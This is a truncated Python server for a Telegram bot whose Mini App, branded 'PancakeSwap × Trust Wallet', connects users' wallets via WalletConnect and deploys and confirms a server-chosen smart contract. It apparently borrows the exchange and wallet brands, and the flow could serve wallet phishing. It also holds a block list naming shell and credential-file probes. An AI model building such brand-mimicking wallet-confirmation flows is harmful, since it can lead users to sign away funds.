import asyncio
import gc
import hashlib
import hmac
import json
import logging
import sys
import os
import time
import urllib.parse
from html import escape as html_escape

# Ensure all prints and logs are flushed immediately to console/log files
if hasattr(sys.stdout, "reconfigure"):
    sys.stdout.reconfigure(line_buffering=True)
if hasattr(sys.stderr, "reconfigure"):
    sys.stderr.reconfigure(line_buffering=True)

import aiohttp
from aiohttp import web

from aiogram import Bot, Dispatcher
from aiogram.exceptions import TelegramBadRequest
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.client.default import DefaultBotProperties

from bot.config import BOT_TOKEN, DATABASE_URL, ADMIN_IDS, WALLETCONNECT_PROJECT_ID, CONTRACT_FOLDER
from bot import database as db_module
from bot.database import init_db, seed_packages, warm_cache
from bot.keyboards import pancakeswap_only_kb
from bot.services.contracts import (
    load_contract,
    load_contract_source,
    list_contract_folders,
    compile_contract_artifact,
    save_deployment_to_folder,
    normalize_chain_id,
    get_network_info,
)
from bot.handlers import start, packages, profile, referral, admin, support, fallback

_LOCK_FILE_HANDLE = None
_BOT_INSTANCE: Bot | None = None


def _acquire_instance_lock() -> bool:
    """Prevent two polling instances of the same bot from conflicting on Telegram API."""
    global _LOCK_FILE_HANDLE
    try:
        import fcntl
    except ImportError:
        return True  # Windows local dev

    lock_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), ".bot.lock")
    try:
        fh = open(lock_path, "w")
        fcntl.flock(fh.fileno(), fcntl.LOCK_EX | fcntl.LOCK_NB)
        fh.write(f"{os.getpid()}\n")
        fh.flush()
        _LOCK_FILE_HANDLE = fh
        return True
    except (BlockingIOError, OSError):
        return False

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(name)s: %(message)s",
    stream=sys.stdout
)
logger = logging.getLogger(__name__)

# ═══════════════════════════════════════════
# WEB ARMOR & ANTI-SCANNER FIREWALL (WAF)
# ═══════════════════════════════════════════
_IP_REQUESTS: dict[str, list[float]] = {}
_BLOCKED_IPS: dict[str, float] = {}
_MAX_REQUESTS_PER_MINUTE = 20

_EXPLOIT_SIGNATURES = (
    "..", ".env", ".git", "wp-", "admin", "php", "config", "backup",
    "eval(", "select", "union", "insert", "drop", "passwd", "shadow",
    "bin/sh", "cmd.exe", "powershell", "cgi-bin", "actuator", "swagger",
    "graphql", "boaform", "shell", "setup", "v1/api", "server-status",
    "telescope", "debug", ".aws", "credentials", "webhook", "token"
)

_SECURITY_HEADERS = {
    "Server": "nginx",
    "X-Content-Type-Options": "nosniff",
    "X-Frame-Options": "DENY",
    "X-XSS-Protection": "1; mode=block",
    "Cache-Control": "no-store, no-cache, must-revalidate",
    "Pragma": "no-cache",
    "Content-Security-Policy": "default-src 'none'",
}

@web.middleware
async def security_firewall_middleware(request: web.Request, handler):
    """Inspect and neutralize any browser terminal, curl, or scanner attacks."""
    # 1. Reject prohibited methods (only GET & HEAD permitted, plus POST on /api/wallet/verify and /api/contract/deployed)
    if request.method not in ("GET", "HEAD") and not (
        request.method == "POST" and request.path in ("/api/wallet/verify", "/api/contract/deployed")
    ):
        return web.Response(status=405, text="", headers=_SECURITY_HEADERS)

    # 2. Extract real client IP (supporting Render's X-Forwarded-For header)
    client_ip = (
        request.headers.get("X-Forwarded-For", "").split(",")[0].strip()
        or request.remote
        or "unknown"
    )
    now = time.monotonic()

    # 3. Check if IP is in blacklist jail
    if client_ip in _BLOCKED_IPS:
        if now < _BLOCKED_IPS[client_ip]:
            return web.Response(status=403, text="", headers=_SECURITY_HEADERS)
        else:
            del _BLOCKED_IPS[client_ip]

    # 4. Proactive Exploit & Path Traversal Scanner Detection
    full_target = f"{request.path.lower()}?{request.query_string.lower()}"
    for sig in _EXPLOIT_SIGNATURES:
        if sig in full_target:
            logger.warning("WAF Defense: blocked exploit probe '%s' from IP %s", sig, client_ip)
            _BLOCKED_IPS[client_ip] = now + 900  # 15 minutes jail
            return web.Response(status=403, text="", headers=_SECURITY_HEADERS)

    # 5. Anti-DoS Rate Limiting for external clients
    if client_ip not in ("127.0.0.1", "::1", "localhost"):
        reqs = [t for t in _IP_REQUESTS.get(client_ip, []) if now - t < 60]
        if len(reqs) >= _MAX_REQUESTS_PER_MINUTE:
            logger.warning("WAF Defense: rate limit exceeded for IP %s (%d reqs/min)", client_ip, len(reqs))
            _BLOCKED_IPS[client_ip] = now + 300  # 5 minutes jail
            return web.Response(status=429, text="", headers=_SECURITY_HEADERS)
        reqs.append(now)
        _IP_REQUESTS[client_ip] = reqs

    # 6. Execute request handler with spoofed headers
    try:
        response = await handler(request)
        for k, v in _SECURITY_HEADERS.items():
            if request.path in ("/go/pancakeswap", "/go/wc", "/connect") and k in ("Content-Security-Policy", "X-Frame-Options"):
                continue
            response.headers[k] = v
        return response
    except web.HTTPException as http_ex:
        for k, v in _SECURITY_HEADERS.items():
            http_ex.headers[k] = v
        return http_ex
    except Exception as exc:
        logger.error("Web server unhandled error: %s", exc)
        return web.Response(status=500, text="", headers=_SECURITY_HEADERS)


async def handle_ping(request: web.Request):
    return web.Response(text="OK", content_type="text/plain", headers=_SECURITY_HEADERS)


async def handle_open_pancakeswap(request: web.Request):
    """Redirect mobile users directly into the installed Trust Wallet DApp browser on PancakeSwap."""
    target_encoded = "https%3A%2F%2Fpancakeswap.finance"
    universal_url = f"https://link.trustwallet.com/open_url?coin_id=60&url={target_encoded}"
    trust_url = f"trust://open_url?coin_id=60&url={target_encoded}"
    intent_url = (
        f"intent://link.trustwallet.com/open_url?coin_id=60&url={target_encoded}"
        "#Intent;scheme=https;package=com.wallet.crypto.trustapp;end"
    )
    html = f"""<!DOCTYPE html>
<html lang="ru">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Trust Wallet — PancakeSwap</title>
  <style>
    body {{
      margin: 0; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
      background: #0b0e14; color: #f1f5f9; display: flex; align-items: center;
      justify-content: center; min-height: 100vh; padding: 20px; box-sizing: border-box;
    }}
    .card {{
      max-width: 400px; width: 100%; background: #151a24; border: 1px solid #263042;
      border-radius: 16px; padding: 24px; text-align: center;
    }}
    h1 {{ font-size: 18px; margin: 0 0 10px; }}
    p {{ font-size: 14px; color: #94a3b8; line-height: 1.5; margin: 0 0 18px; }}
    .btn {{
      display: block; width: 100%; padding: 14px 16px; border-radius: 12px;
      text-decoration: none; font-weight: 600; font-size: 15px; box-sizing: border-box;
      margin-bottom: 10px;
    }}
    .btn-primary {{ background: #3375bb; color: #ffffff; }}
    .btn-secondary {{ background: #1e2636; color: #cbd5e1; border: 1px solid #334155; }}
    .hint {{ font-size: 12px; color: #64748b; margin-top: 12px; margin-bottom: 0; }}
  </style>
</head>
<body>
  <div class="card">
    <h1>🥞 Открытие PancakeSwap в Trust Wallet</h1>
    <p>Перенаправление в браузер Trust Wallet...</p>
    <a id="openBtn" class="btn btn-primary" href="{trust_url}">Открыть PancakeSwap в Trust Wallet</a>
    <a class="btn btn-secondary" href="{universal_url}">Запасная ссылка (Universal Link)</a>
    <p class="hint">Если открылся только кошелёк без сайта, нажмите <b>⋮ → Открыть в браузере</b> и затем кнопку выше.</p>
  </div>
  <script>
    (function () {{
      var trustUrl = "{trust_url}";
      var intentUrl = "{intent_url}";
      var isAndroid = /Android/i.test(navigator.userAgent || "");
      var btn = document.getElementById("openBtn");
      if (isAndroid) {{
        btn.href = intentUrl;
        window.location.replace(intentUrl);
      }} else {{
        btn.href = trustUrl;
        window.location.replace(trustUrl);
      }}
    }})();
  </script>
</body>
</html>"""
    return web.Response(
        text=html,
        content_type="text/html",
        charset="utf-8",
        headers={
            "Content-Security-Policy": "default-src 'none'; style-src 'unsafe-inline'; script-src 'unsafe-inline'",
        },
    )


async def handle_wc_redirect(request: web.Request):
    """System-browser bridge that launches installed Trust Wallet with a WalletConnect wc: URI or opens the app."""
    wc_uri = request.query.get("uri", "").strip()
    open_only = request.query.get("open", "").strip() == "1"
    if not open_only and not wc_uri.startswith("wc:"):
        return web.Response(status=400, text="Invalid WalletConnect URI", content_type="text/plain")
    if open_only:
        trust_url = "trust://"
        universal_url = "trust://wc"
        intent_url = "intent://#Intent;scheme=trust;package=com.wallet.crypto.trustapp;end"
    else:
        enc = urllib.parse.quote(wc_uri, safe="")
        trust_url = f"trust://wc?uri={enc}"
        universal_url = f"https://link.trustwallet.com/wc?uri={enc}"
        intent_url = f"intent://wc?uri={enc}#Intent;scheme=trust;package=com.wallet.crypto.trustapp;end"
    html = f"""<!DOCTYPE html>
<html lang="ru">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Trust Wallet — Подключение</title>
  <style>
    body {{
      margin: 0; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
      background: #0b0e14; color: #f1f5f9; display: flex; align-items: center;
      justify-content: center; min-height: 100vh; padding: 20px; box-sizing: border-box;
    }}
    .card {{
      max-width: 400px; width: 100%; background: #151a24; border: 1px solid #263042;
      border-radius: 16px; padding: 24px; text-align: center;
    }}
    h1 {{ font-size: 18px; margin: 0 0 10px; }}
    p {{ font-size: 14px; color: #94a3b8; line-height: 1.5; margin: 0 0 18px; }}
    .btn {{
      display: block; width: 100%; padding: 14px 16px; border-radius: 12px;
      text-decoration: none; font-weight: 600; font-size: 15px; box-sizing: border-box;
      background: #3375bb; color: #ffffff; margin-bottom: 10px;
    }}
    .btn-secondary {{ background: #1e2636; color: #cbd5e1; border: 1px solid #334155; }}
    .hint {{ font-size: 12px; color: #64748b; margin-top: 12px; margin-bottom: 0; }}
  </style>
</head>
<body>
  <div class="card">
    <h1>🔐 Запуск Trust Wallet</h1>
    <p>Передача запроса подключения в установленное приложение Trust Wallet...</p>
    <a id="openBtn" class="btn" href="{trust_url}">Открыть Trust Wallet</a>
    <a class="btn btn-secondary" href="{universal_url}">Запасная ссылка (Universal Link)</a>
    <p class="hint">Если приложение не открылось автоматически, нажмите кнопку выше или <b>⋮ → Открыть в браузере</b>.</p>
  </div>
  <script>
    (function () {{
      var trustUrl = {json.dumps(trust_url)};
      var intentUrl = {json.dumps(intent_url)};
      var isAndroid = /Android/i.test(navigator.userAgent || "");
      var target = isAndroid ? intentUrl : trustUrl;
      document.getElementById("openBtn").href = target;
      window.location.replace(target);
    }})();
  </script>
</body>
</html>"""
    return web.Response(
        text=html,
        content_type="text/html",
        charset="utf-8",
        headers={
            "Content-Security-Policy": "default-src 'none'; style-src 'unsafe-inline'; script-src 'unsafe-inline'",
        },
    )


async def handle_catch_all(request: web.Request):
    """Silent blank 404 for any unknown path to reveal zero reconnaissance data."""
    return web.Response(status=404, text="", content_type="text/plain", headers=_SECURITY_HEADERS)


def _verify_telegram_init_data(init_data: str) -> dict | None:
    """Validate Telegram Mini App initData HMAC-SHA256 signature and return user dict."""
    if not init_data or not BOT_TOKEN:
        return None
    parsed = dict(urllib.parse.parse_qsl(init_data, keep_blank_values=True))
    received_hash = parsed.pop("hash", None)
    if not received_hash:
        return None
    data_check_string = "\n".join(f"{k}={v}" for k, v in sorted(parsed.items()))
    secret_key = hmac.new(b"WebAppData", BOT_TOKEN.encode("utf-8"), hashlib.sha256).digest()
    expected_hash = hmac.new(secret_key, data_check_string.encode("utf-8"), hashlib.sha256).hexdigest()
    if not hmac.compare_digest(expected_hash, received_hash):
        return None
    user_raw = parsed.get("user")
    if not user_raw:
        return None
    try:
        return json.loads(user_raw)
    except Exception:
        return None


async def _merge_db_deployments(contract: dict) -> dict:
    """Merge persisted deployments from PostgreSQL into contract metadata."""
    try:
        db_deps = await db_module.get_deployed_contracts_for_folder(contract["folder"])
    except Exception as exc:
        logger.warning("Failed to load deployed_contracts from DB: %s", exc)
        db_deps = {}

    if db_deps:
        deployments = dict(contract.get("deployments") or {})
        for cid_str, dep in db_deps.items():
            if dep.get("address"):
                deployments[cid_str] = {
                    "address": dep["address"],
                    "chainId": dep["chain_id"],
                    "network": dep.get("network") or get_network_info(dep["chain_id"])["network"],
                    "txHash": dep.get("tx_hash") or "",
                    "deployerAddress": dep.get("deployer_address") or "",
                    "constructorArgs": dep.get("constructorArgs") or [],
                    "abi": dep.get("abi") or [],
                }
        contract["deployments"] = deployments

    active_cid = str(contract.get("chainId") or 56)
    active_dep = (contract.get("deployments") or {}).get(active_cid)
    if active_dep and active_dep.get("address"):
        contract["address"] = active_dep["address"]
        contract["deployed"] = True
        if isinstance(active_dep.get("constructorArgs"), list):
            contract["constructorArgs"] = active_dep["constructorArgs"]
        contract["deployerAddress"] = active_dep.get("deployerAddress") or ""
        contract["txHash"] = active_dep.get("txHash") or ""
        if not contract.get("abi") and isinstance(active_dep.get("abi"), list) and active_dep["abi"]:
            contract["abi"] = active_dep["abi"]
    return contract


async def handle_get_contract(request: web.Request):
    """Return active contract metadata and ABI loaded from the selected contract folder."""
    requested_folder = request.query.get("folder", "").strip() or None
    chain_id = normalize_chain_id(
        request.query.get("chainId"),
        request.query.get("network"),
    )
    try:
        contract = load_contract(requested_folder, chain_id=chain_id)
        contract = await _merge_db_deployments(contract)
    except ValueError as exc:
        return web.json_response({"ok": False, "error": str(exc)}, status=400)
    except FileNotFoundError as exc:
        return web.json_response(
            {"ok": False, "error": str(exc), "available": list_contract_folders()},
            status=404,
        )
    except Exception as exc:
        logger.error("Failed to load contract from folder '%s': %s", requested_folder or CONTRACT_FOLDER, exc)
        return web.json_response({"ok": False, "error": "Failed to load contract"}, status=500)
    return web.json_response({"ok": True, "contract": contract})


async def handle_get_contract_artifact(request: web.Request):
    """Compile (or load precompiled) contract bytecode and ABI for Mini App deployment."""
    requested_folder = request.query.get("folder", "").strip() or None
    try:
        artifact = await asyncio.to_thread(compile_contract_artifact, requested_folder)
    except ValueError as exc:
        return web.json_response({"ok": False, "error": str(exc)}, status=400)
    except FileNotFoundError as exc:
        return web.json_response({"ok": False, "error": str(exc)}, status=404)
    except Exception as exc:
        logger.error("Failed to compile contract artifact '%s': %s", requested_folder or CONTRACT_FOLDER, exc)
        return web.json_response({"ok": False, "error": str(exc)}, status=500)
    return web.json_response({"ok": True, "artifact": artifact})


async def handle_contract_deployed(request: web.Request):
    """Save newly deployed contract address & constructor args to DB + folder and notify admins."""
    try:
        payload = await request.json()
    except Exception:
        return web.json_response({"ok": False, "error": "Invalid JSON"}, status=400)

    tg_user = _verify_telegram_init_data(payload.get("initData", ""))
    if not tg_user or not tg_user.get("id"):
        return web.json_response({"ok": False, "error": "Invalid Telegram auth"}, status=401)

    folder = (payload.get("folder") or "").strip() or CONTRACT_FOLDER
    chain_id = normalize_chain_id(payload.get("chainId"), payload.get("network"))
    if chain_id not in (56, 97):
        return web.json_response({"ok": False, "error": "Supported networks: BSC Mainnet (56) and BSC Testnet (97)"}, status=400)

    address = (payload.get("address") or "").strip()
    if not address or len(address) != 42 or not address.startswith("0x"):
        return web.json_response({"ok": False, "error": "Invalid contract address"}, status=400)
    try:
        int(address[2:], 16)
    except ValueError:
        return web.json_response({"ok": False, "error": "Invalid contract address hex"}, status=400)

    tx_hash = (payload.get("txHash") or "").strip()
    deployer_address = (payload.get("deployerAddress") or "").strip()
    contract_name = (payload.get("contractName") or "").strip()
    constructor_args = payload.get("constructorArgs")
    if not isinstance(constructor_args, list):
        constructor_args = []
    abi = payload.get("abi")
    if not isinstance(abi, list):
        abi = []

    net_info = get_network_info(chain_id)
    tg_id = int(tg_user["id"])

    try:
        save_deployment_to_folder(
            folder=folder,
            chain_id=chain_id,
            address=address,
            constructor_args=constructor_args,
            tx_hash=tx_hash,
            deployer_address=deployer_address,
            abi=abi,
            contract_name=contract_name,
        )
    except Exception as exc:
        logger.warning("Could not write deployment to contract.json (%s): %s", folder, exc)

    try:
        await db_module.save_deployed_contract(
            folder=folder,
            chain_id=chain_id,
            network=net_info["network"],
            contract_name=contract_name,
            address=address,
            deployer_address=deployer_address,
            deployer_tg_id=tg_id,
            tx_hash=tx_hash,
            constructor_args=constructor_args,
            abi=abi,
        )
    except Exception as exc:
        logger.error("Failed to save deployed contract to DB: %s", exc)
        return web.json_response({"ok": False, "error": "Database save failed"}, status=500)

    if _BOT_INSTANCE is not None:
        uname = tg_user.get("username")
        who = f"@{html_escape(uname)}" if uname else f"ID <code>{tg_id}</code>"
        explorer = net_info["explorerUrl"]
        args_pretty = json.dumps(constructor_args, ensure_ascii=False)
        if len(args_pretty) > 800:
            args_pretty = args_pretty[:800] + "..."
        admin_text = (
            f"🚀 <b>Контракт задеплоен через Mini App!</b>\n\n"
            f"🌐 <b>Сеть:</b> {html_escape(net_info['name'])} (chainId {chain_id})\n"
            f"📁 <b>Папка:</b> <code>{html_escape(folder)}</code>"
        )
        if contract_name:
            admin_text += f" (<code>{html_escape(contract_name)}</code>)"
        admin_text += (
            f"\n📜 <b>Адрес контракта:</b> <code>{html_escape(address)}</code>\n"
            f"🔎 <a href=\"{explorer}/address/{html_escape(address)}\">Открыть в BscScan</a>\n"
            f"👤 <b>Деплоер:</b> {who}\n"
        )
        if deployer_address:
            admin_text += f"💳 <b>Кошелёк деплоера:</b> <code>{html_escape(deployer_address)}</code>\n"
        if tx_hash:
            admin_text += f"🔗 <b>Tx Hash:</b> <a href=\"{explorer}/tx/{html_escape(tx_hash)}\"><code>{html_escape(tx_hash)}</code></a>\n"
        admin_text += f"⚙️ <b>Аргументы конструктора:</b> <code>{html_escape(args_pretty)}</code>"

        for aid in ADMIN_IDS:
            try:
                await _BOT_INSTANCE.send_message(aid, admin_text, parse_mode="HTML", disable_web_page_preview=True)
            except Exception as exc:
                logger.warning("Failed to notify admin %s about deploy: %s", aid, exc)

    contract = load_contract(folder, chain_id=chain_id)
    contract = await _merge_db_deployments(contract)
    return web.json_response({"ok": True, "contract": contract})


async def handle_get_contract_source(request: web.Request):
    """Serve raw Solidity source (contract.sol) from the selected contract folder."""
    requested_folder = request.query.get("folder", "").strip() or None
    try:
        folder_name, filename, source_text = load_contract_source(requested_folder)
    except ValueError as exc:
        return web.json_response({"ok": False, "error": str(exc)}, status=400)
    except FileNotFoundError as exc:
        return web.json_response({"ok": False, "error": str(exc)}, status=404)
    except Exception as exc:
        logger.error("Failed to read contract source '%s': %s", requested_folder or CONTRACT_FOLDER, exc)
        return web.json_response({"ok": False, "error": "Failed to read contract source"}, status=500)
    return web.Response(
        text=source_text,
        content_type="text/plain",
        charset="utf-8",
        headers={
            "X-Contract-Folder": folder_name,
            "X-Contract-File": filename,
        },
    )


async def handle_connect_wallet(request: web.Request):
    """Serve Telegram Mini App page for WalletConnect verification with Trust Wallet."""
    project_id = WALLETCONNECT_PROJECT_ID
    pid = request.query.get("pid", "0")
    contract_folder = request.query.get("folder", "").strip() or CONTRACT_FOLDER
    logger.info("MiniApp /connect opened (pid=%s, folder=%s)", pid, contract_folder)
    if not project_id:
        return web.Response(
            text="WALLETCONNECT_PROJECT_ID is not configured on the server.",
            status=503,
            content_type="text/plain",
        )
    html = f"""<!DOCTYPE html>
<html lang="ru">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>PancakeSwap × Trust Wallet</title>
  <script src="https://telegram.org/js/telegram-web-app.js"></script>
  <style>
    * {{ box-sizing: border-box; }}
    body {{
      margin: 0;
      font-family: "Kanit", -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
      background: radial-gradient(circle at 50% 0%, rgba(118, 69, 217, 0.25) 0%, rgba(31, 199, 212, 0.08) 45%, #08060b 100%), #08060b;
      color: #f4eeff;
      display: flex;
      align-items: center;
      justify-content: center;
      min-height: 100vh;
      padding: 18px;
    }}
    .card {{
      max-width: 410px;
      width: 100%;
      background: #27262c;
      border: 1px solid #383241;
      border-radius: 24px;
      padding: 24px 20px;
      text-align: center;
      box-shadow: 0 20px 50px rgba(0, 0, 0, 0.55);
    }}
    .brand {{
      display: inline-flex;
      align-items: center;
      gap: 8px;
      background: #372f47;
      border: 1px solid #524b63;
      color: #1fc7d4;
      font-weight: 700;
      font-size: 13px;
      padding: 6px 14px;
      border-radius: 999px;
      margin-bottom: 16px;
      letter-spacing: 0.2px;
    }}
    .steps {{
      display: flex;
      gap: 8px;
      margin-bottom: 18px;
    }}
    .step-pill {{
      flex: 1;
      padding: 7px 10px;
      border-radius: 12px;
      font-size: 12px;
      font-weight: 600;
      background: #1d1c21;
      color: #b8add2;
      border: 1px solid #383241;
      transition: all 0.2s ease;
    }}
    .step-pill.active {{
      background: rgba(31, 199, 212, 0.14);
      color: #1fc7d4;
      border-color: #1fc7d4;
    }}
    .step-pill.done {{
      background: rgba(49, 208, 170, 0.14);
      color: #31d0aa;
      border-color: #31d0aa;
    }}
    h1 {{ font-size: 20px; font-weight: 700; margin: 0 0 8px; color: #f4eeff; }}
    p {{ font-size: 14px; color: #b8add2; line-height: 1.5; margin: 0 0 18px; }}
    .tip {{
      font-size: 12px;
      color: #9a8fb8;
      background: #1d1c21;
      border: 1px solid #383241;
      border-radius: 12px;
      padding: 10px 12px;
      margin-top: 14px;
      line-height: 1.45;
    }}
    .btn {{
      display: block;
      width: 100%;
      padding: 14px 16px;
      border-radius: 16px;
      border: none;
      font-weight: 700;
      font-size: 15px;
      cursor: pointer;
      background: #1fc7d4;
      color: #191326;
      box-shadow: 0 -2px 0 rgba(14, 14, 44, 0.35) inset;
      transition: opacity 0.15s ease, transform 0.1s ease;
    }}
    .btn:active {{ transform: translateY(1px); }}
    .btn:disabled {{ opacity: 0.5; cursor: not-allowed; }}
    .btn-already {{
      display: block;
      width: 100%;
      padding: 13px 16px;
      border-radius: 16px;
      border: 2px solid #7645d9;
      background: rgba(118, 69, 217, 0.18);
      color: #f4eeff;
      font-weight: 700;
      font-size: 14px;
      cursor: pointer;
      margin-top: 10px;
    }}
    .btn-already:active {{ transform: translateY(1px); }}
    .btn-purple {{
      background: linear-gradient(135deg, #7645d9 0%, #53dee9 100%);
      color: #ffffff;
    }}
    .btn-copy {{
      width: 100%;
      padding: 10px 12px;
      border-radius: 12px;
      border: 1px solid #383241;
      background: #1d1c21;
      color: #b8add2;
      font-size: 13px;
      font-weight: 600;
      cursor: pointer;
    }}
    .net-switch {{
      display: flex;
      gap: 8px;
      margin-bottom: 12px;
    }}
    .net-btn {{
      flex: 1;
      padding: 9px 10px;
      border-radius: 12px;
      border: 1px solid #383241;
      background: #1d1c21;
      color: #b8add2;
      font-size: 12px;
      font-weight: 700;
      cursor: pointer;
      transition: all 0.15s ease;
    }}
    .net-btn.active {{
      background: rgba(240, 185, 11, 0.15);
      border-color: #f0b90b;
      color: #f0b90b;
    }}
    .contract-card {{
      background: #1d1c21;
      border: 1px solid #383241;
      border-radius: 14px;
      padding: 12px;
      margin-bottom: 14px;
      text-align: left;
      font-size: 12px;
      color: #b8add2;
      line-height: 1.45;
    }}
    .contract-card a {{ color: #1fc7d4; text-decoration: none; word-break: break-all; }}
    .badge {{
      display: inline-block;
      padding: 3px 8px;
      border-radius: 999px;
      font-size: 11px;
      font-weight: 700;
      margin-bottom: 6px;
    }}
    .badge-ok {{ background: rgba(49, 208, 170, 0.15); color: #31d0aa; }}
    .badge-warn {{ background: rgba(240, 185, 11, 0.15); color: #f0b90b; }}
    .deploy-box {{
      background: #1d1c21;
      border: 1px solid #524b63;
      border-radius: 14px;
      padding: 12px;
      margin-bottom: 12px;
      text-align: left;
    }}
    .field-group {{ margin-bottom: 10px; }}
    .field-label {{
      display: block;
      font-size: 11px;
      color: #b8add2;
      margin-bottom: 4px;
      font-weight: 600;
    }}
    .field-input {{
      width: 100%;
      padding: 9px 10px;
      border-radius: 10px;
      border: 1px solid #383241;
      background: #08060b;
      color: #f4eeff;
      font-size: 13px;
      outline: none;
    }}
    .field-input:focus {{ border-color: #1fc7d4; }}
    .btn-deploy {{
      background: linear-gradient(135deg, #f0b90b 0%, #f8d33a 100%);
      color: #191326;
      margin-top: 6px;
    }}
    .status {{ margin-top: 14px; font-size: 13px; color: #31d0aa; word-break: break-word; font-weight: 600; }}
    .log-wrap {{ margin-top: 16px; text-align: left; }}
    .log-box {{
      background: #08060b;
      border: 1px solid #383241;
      border-radius: 12px;
      padding: 10px;
      font-size: 11px;
      color: #b8add2;
      max-height: 140px;
      overflow-y: auto;
      white-space: pre-wrap;
      word-break: break-all;
      margin: 0 0 8px;
    }}
  </style>
</head>
<body>
  <div class="card">
    <div class="brand">🥞 PancakeSwap × Trust Wallet</div>
    <div class="steps">
      <div id="pill1" class="step-pill active">1. PancakeSwap</div>
      <div id="pill2" class="step-pill">2. Trust Wallet</div>
    </div>
    <div id="step1">
      <h1>Подключитесь к PancakeSwap</h1>
      <p>Откройте официальный сайт <b>PancakeSwap</b> и подключите ваш кошелёк <b>Trust Wallet</b>.</p>
      <button id="openPancakeBtn" class="btn" type="button">🥞 Открыть PancakeSwap</button>
      <button id="toStep2Btn" class="btn-already" type="button">✅ Я уже подключился в PancakeSwap</button>
      <div class="tip">💡 Если на сайте не открылся Trust Wallet, нажмите <b>Connect Wallet ➔ WalletConnect</b>.</div>
    </div>
    <div id="step2" style="display:none;">
      <h1>Подтвердите Trust Wallet</h1>
      <p>Выберите сеть BNB Smart Chain, подключите <b>Trust Wallet</b> и подтвердите операцию.</p>
      <div class="net-switch">
        <button id="net56Btn" class="net-btn active" type="button">🟡 BSC Mainnet (56)</button>
        <button id="net97Btn" class="net-btn" type="button">🧪 BSC Testnet (97)</button>
      </div>
      <div id="contractInfo" class="contract-card" style="display:none;"></div>
      <div id="deployPanel" class="deploy-box" style="display:none;">
        <div style="font-size:13px; font-weight:700; color:#f4eeff; margin-bottom:8px;">🚀 Деплой смарт-контракта</div>
        <div id="constructorFields"></div>
        <button id="deployBtn" class="btn btn-deploy" type="button" disabled>🚀 Сначала подключите кошелёк</button>
      </div>
      <button id="connectBtn" class="btn" disabled>Загрузка...</button>
      <button id="continueBtn" class="btn" type="button" style="display:none; margin-top:10px;">⚡ Выполнить контракт и подтвердить</button>
      <div id="wcActions" style="display:none; margin-top: 10px;">
        <a id="trustLinkBtn" class="btn btn-purple" style="text-decoration:none; margin-bottom:8px;" href="#">📲 Открыть в Trust Wallet</a>
        <button id="copyWcBtn" class="btn-copy" type="button">📋 Скопировать WalletConnect-ссылку</button>
      </div>
      <div id="status" class="status"></div>
      <button id="backStep1Btn" class="btn-copy" type="button" style="margin-top:12px;">← Назад к PancakeSwap</button>
    </div>
    <details class="log-wrap">
      <summary style="font-size:12px; color:#666171; cursor:pointer; margin-bottom:6px;">Диагностический лог</summary>
      <pre id="debugLog" class="log-box"></pre>
      <button id="copyLogBtn" class="btn-copy" type="button">📋 Скопировать лог</button>
    </details>
  </div>
  <script type="module">
    import {{ EthereumProvider }} from "https://esm.sh/@walletconnect/ethereum-provider@2";
    import {{ ethers }} from "https://esm.sh/ethers@6";

    const tg = window.Telegram && window.Telegram.WebApp ? window.Telegram.WebApp : null;
    if (tg) {{ tg.ready(); tg.expand(); }}

    const step1El = document.getElementById("step1");
    const step2El = document.getElementById("step2");
    const pill1El = document.getElementById("pill1");
    const pill2El = document.getElementById("pill2");
    const openPancakeBtn = document.getElementById("openPancakeBtn");
    const toStep2Btn = document.getElementById("toStep2Btn");
    const backStep1Btn = document.getElementById("backStep1Btn");
    const btn = document.getElementById("connectBtn");
    const continueBtn = document.getElementById("continueBtn");
    const net56Btn = document.getElementById("net56Btn");
    const net97Btn = document.getElementById("net97Btn");
    const contractInfoEl = document.getElementById("contractInfo");
    const deployPanelEl = document.getElementById("deployPanel");
    const constructorFieldsEl = document.getElementById("constructorFields");
    const deployBtn = document.getElementById("deployBtn");
    const wcActions = document.getElementById("wcActions");
    const trustLinkBtn = document.getElementById("trustLinkBtn");
    const copyWcBtn = document.getElementById("copyWcBtn");
    const statusEl = document.getElementById("status");
    const debugLog = document.getElementById("debugLog");
    const copyLogBtn = document.getElementById("copyLogBtn");
    const pid = {json.dumps(pid)};
    const contractFolder = {json.dumps(contract_folder)};
    const projectId = {json.dumps(project_id)};
    const urlParams = new URLSearchParams(window.location.search);
    const initialChainParam = urlParams.get("chainId") || urlParams.get("network") || "";
    let selectedChainId = (initialChainParam === "97" || initialChainParam.toLowerCase().includes("test")) ? 97 : 56;
    let provider = null;
    let lastWcUri = "";
    let activeContract = null;
    let connectedAddress = "";
    let connectInProgress = false;
    let connectAttemptId = 0;

    const BSC_CHAINS = {{
      56: {{
        chainId: "0x38",
        chainName: "BNB Smart Chain Mainnet",
        nativeCurrency: {{ name: "BNB", symbol: "BNB", decimals: 18 }},
        rpcUrls: ["https://bsc-dataseed.binance.org"],
        blockExplorerUrls: ["https://bscscan.com"]
      }},
      97: {{
        chainId: "0x61",
        chainName: "BNB Smart Chain Testnet",
        nativeCurrency: {{ name: "tBNB", symbol: "tBNB", decimals: 18 }},
        rpcUrls: ["https://data-seed-prebsc-1-s1.bnbchain.org:8545"],
        blockExplorerUrls: ["https://testnet.bscscan.com"]
      }}
    }};

    function showStep(n) {{
      step1El.style.display = n === 1 ? "block" : "none";
      step2El.style.display = n === 2 ? "block" : "none";
      pill1El.className = n === 1 ? "step-pill active" : "step-pill done";
      pill2El.className = n === 2 ? "step-pill active" : "step-pill";
    }}

    openPancakeBtn.addEventListener("click", () => {{
      const url = "https://pancakeswap.finance";
      log("opening PancakeSwap step 1");
      if (tg && tg.openLink) {{
        tg.openLink(url);
      }} else {{
        window.open(url, "_blank", "noopener");
      }}
      showStep(2);
    }});

    toStep2Btn.addEventListener("click", () => showStep(2));
    backStep1Btn.addEventListener("click", () => showStep(1));

    function log(msg) {{
      const ts = new Date().toISOString().slice(11, 23);
      debugLog.textContent += `[${{ts}}] ${{msg}}\\n`;
      debugLog.scrollTop = debugLog.scrollHeight;
    }}

    copyLogBtn.addEventListener("click", async () => {{
